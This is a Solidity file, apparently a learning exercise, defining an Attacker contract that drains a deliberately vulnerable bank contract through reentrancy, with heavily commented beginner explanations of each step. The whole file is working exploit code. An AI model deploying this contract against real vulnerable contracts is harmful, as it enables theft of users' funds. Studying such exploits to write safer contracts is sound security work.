//SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;
import {VulnerableBank} from "./VulnerableBank.sol"; //this line tells the soli that m going to use this contract in this ffile

contract Attacker {
    VulnerableBank public bank; // create a bank variable that referres VulnerableBank
    uint256 public attackAmount; //remeber how much we deposited , so we always ask to withdraw the same amount

    constructor(address _bank) {
        //this runs once , only when the contract is first created and never again , it recives one input in this case is  "_bank" which is the adress of the bank to attack
        bank = VulnerableBank(_bank); //this line says "treat this adress as a VulnerableBank" so we can simply say bank.desposit bank.withdraw
    }

    function attack() external payable {
        attackAmount = msg.value; //saves how much ETH we sent into this call , into our attackAmount var , so we can reuse that number later on
        bank.deposit{value: attackAmount}(); //Calls the bank's deposit function , sending attackAmout of ETHH along with it
        bank.withdraw(attackAmount); //calls the bank's withdraw , asking for the same amount back , this what starts the expoit : the bank will try to send the money , and the moment the vulnerable bank's mistake kicks in
    }

    receive() external payable {
        //this function is called whenever it recives Eth its fully automated so it basicly say "this is what i should do whenever money lands on me."

        if (address(bank).balance >= attackAmount) {
            //peek at the bank's wallet does it still have enough left for another round?
            try bank.withdraw(attackAmount) {} catch {} //if there is enough , ask the bank for the same amount again and agin right now before the bank even finished the first time
        } //the try catch is just a safety net around that ask " if this particular req gets refused for any reason , just stop quitely
    }
}
